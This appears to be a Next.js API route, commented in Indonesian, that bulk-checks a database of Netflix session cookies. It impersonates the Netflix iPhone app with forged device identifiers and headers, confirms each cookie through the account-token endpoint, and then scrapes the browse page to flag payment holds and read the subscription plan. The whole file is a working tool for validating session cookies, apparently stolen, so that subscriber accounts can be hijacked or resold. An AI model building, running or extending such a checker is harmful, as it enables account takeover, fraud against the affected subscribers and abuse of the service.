// pages/api/stats.js
import fs from 'fs';
import path from 'path';

const API_URL = 'https://ios.prod.ftl.netflix.com/iosui/user/15.48';

const QUERY_PARAMS = {
  appVersion: '15.48.1',
  device_type: 'NFAPPL-02-',
  esn: 'NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200',
  idiom: 'phone',
  iosVersion: '15.8.5',
  isTablet: 'false',
  languages: 'en-US',
  locale: 'en-US',
  model: 'saget',
  modelType: 'IPHONE8-1',
  odpAware: 'true',
  path: '["account","token","default"]',
  pathFormat: 'graph',
  pixelDensity: '2.0',
  progressive: 'false',
  responseFormat: 'json',
};

const BASE_HEADERS = {
  'User-Agent': 'Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)',
  'x-netflix.request.attempt': '1',
  'x-netflix.request.client.user.guid': 'A4CS633D7VCBPE2GPK2HL4EKOE',
  'x-netflix.context.profile-guid': 'A4CS633D7VCBPE2GPK2HL4EKOE',
  'x-netflix.request.routing': '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
  'x-netflix.context.app-version': '15.48.1',
  'x-netflix.argo.translated': 'true',
  'x-netflix.context.form-factor': 'phone',
  'x-netflix.context.sdk-version': '2012.4',
  'x-netflix.client.appversion': '15.48.1',
  'x-netflix.context.max-device-width': '375',
  'x-netflix.context.ab-tests': '',
  'x-netflix.context.locales': 'en-US',
  'x-netflix.context.top-level-uuid': '90AFE39F-ADF1-4D8A-B33E-528730990FE3',
  'x-netflix.client.iosversion': '15.8.5',
  'accept-language': 'en-US;q=1',
  'x-netflix.argo.abtests': '',
  'x-netflix.context.os-version': '15.8.5',
  'x-netflix.request.client.context': '{"appState":"foreground"}',
  'x-netflix.context.ui-flavor': 'argo',
  'x-netflix.argo.nfnsm': '9',
  'x-netflix.context.pixel-density': '2.0',
  'x-netflix.request.toplevel.uuid': '90AFE39F-ADF1-4D8A-B33E-528730990FE3',
  'x-netflix.request.client.timezoneid': 'Asia/Jakarta',
};

function sanitizeCookie(cookieStr) {
  return String(cookieStr || '').replace(/[\r\n]+/g, '; ').trim();
}

function extractPlanFromHtml(html) {
  if (!html) return 'Tidak diketahui';
  const normalized = html.replace(/\\"/g, '"');

  const patterns = [
    /"localizedPlanName"\s*:\s*"([^"]+)"/,
    /"planName"\s*:\s*"([^"]+)"/,
    /"memberPlan"\s*:\s*"([^"]+)"/,
    /"currentPlan"\s*:\s*"([^"]+)"/,
    /"plan"\s*:\s*\{[^}]*?"name"\s*:\s*"([^"]+)"/,
    /"subscriptionPlan"\s*:\s*"([^"]+)"/,
    /"planCode"\s*:\s*"([^"]+)"/,
  ];

  for (const pat of patterns) {
    const m = normalized.match(pat);
    if (m && m[1]) return m[1].trim();
  }

  const upper = normalized.toUpperCase();
  if (upper.includes('ULTRA HD') || upper.includes('4K')) return 'Premium (4K)';
  if (upper.includes('HD') && !upper.includes('SD')) return 'Standard (HD)';
  if (upper.includes('SD')) return 'Basic (SD)';
  if (upper.includes('WITH ADS')) return 'Standard with Ads';

  return 'Tidak diketahui';
}

async function checkAccount(cookieStr) {
  const cleanCookie = sanitizeCookie(cookieStr);

  // 1. Cek API Mobile
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), 10000);

  try {
    const url = new URL(API_URL);
    Object.entries(QUERY_PARAMS).forEach(([k, v]) => url.searchParams.append(k, v));

    const response = await fetch(url.toString(), {
      method: 'GET',
      headers: { ...BASE_HEADERS, Cookie: cleanCookie },
      signal: controller.signal,
    });

    if (!response.ok) return { valid: false, reason: 'API_HTTP_ERROR' };

    const data = await response.json();
    const token = data?.value?.account?.token?.default?.token;
    if (!token) return { valid: false, reason: 'TOKEN_NOT_FOUND' };

    // 2. Cek Web (Hold Pay + Plan)
    const webController = new AbortController();
    const webTimeoutId = setTimeout(() => webController.abort(), 8000);

    try {
      const webResp = await fetch('https://www.netflix.com/browse', {
        headers: {
          Cookie: cleanCookie,
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
          'Accept-Language': 'en-US,en;q=0.9',
        },
        redirect: 'follow',
        signal: webController.signal,
      });

      const html = await webResp.text();
      const htmlLower = html.toLowerCase();

      const holdKeywords = [
        'update your payment information',
        'unable to process your last payment',
        'perbarui informasi pembayaran',
        'add a payment method',
        'your account is on hold',
        'akun anda ditangguhkan',
      ];
      if (holdKeywords.some((kw) => htmlLower.includes(kw))) {
        return { valid: false, reason: 'HOLD_PAY' };
      }

      const plan = extractPlanFromHtml(html);
      return { valid: true, plan };
    } catch (e) {
      return { valid: false, reason: 'WEB_ERROR' };
    } finally {
      clearTimeout(webTimeoutId);
    }
  } catch (e) {
    if (e.name === 'AbortError') return { valid: false, reason: 'TIMEOUT' };
    return { valid: false, reason: 'ERROR' };
  } finally {
    clearTimeout(timeoutId);
  }
}

export default async function handler(req, res) {
  if (req.method !== 'GET') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  try {
    const filePath = path.join(process.cwd(), 'data', 'cookies.json');
    if (!fs.existsSync(filePath)) {
      return res.status(500).json({ error: 'Database cookies.json tidak ditemukan' });
    }

    const fileContents = fs.readFileSync(filePath, 'utf8');
    const cookies = JSON.parse(fileContents);

    if (!Array.isArray(cookies) || cookies.length === 0) {
      return res.status(404).json({ error: 'Tidak ada cookie di dalam database' });
    }

    // Batasi jumlah yang dicek agar tidak timeout (misal 30 akun pertama)
    const limit = 30;
    const toCheck = cookies.slice(0, limit);

    const planCounts = {};
    let totalChecked = 0;
    let totalValid = 0;
    let totalInvalid = 0;

    // Proses paralel terbatas (3 worker)
    const results = [];
    const chunks = [];
    for (let i = 0; i < toCheck.length; i += 3) {
      chunks.push(toCheck.slice(i, i + 3));
    }

    for (const chunk of chunks) {
      const chunkResults = await Promise.all(
        chunk.map(async (cookieItem) => {
          const cookieStr = typeof cookieItem === 'object' ? JSON.stringify(cookieItem) : String(cookieItem);
          if (!cookieStr.includes('NetflixId=')) {
            return { valid: false, reason: 'NO_NETFLIX_ID' };
          }
          return await checkAccount(cookieStr);
        })
      );
      results.push(...chunkResults);
    }

    for (const r of results) {
      totalChecked++;
      if (r.valid) {
        totalValid++;
        const plan = r.plan || 'Tidak diketahui';
        planCounts[plan] = (planCounts[plan] || 0) + 1;
      } else {
        totalInvalid++;
      }
    }

    // Urutkan paket berdasarkan jumlah terbanyak
    const sortedPlans = Object.entries(planCounts)
      .sort((a, b) => b[1] - a[1])
      .map(([plan, count]) => ({ plan, count }));

    return res.status(200).json({
      totalInDatabase: cookies.length,
      checked: totalChecked,
      valid: totalValid,
      invalid: totalInvalid,
      plans: sortedPlans,
      note: `Hanya ${limit} akun pertama yang dicek untuk menghemat waktu.`,
    });
  } catch (error) {
    return res.status(500).json({ error: error.message });
  }
}
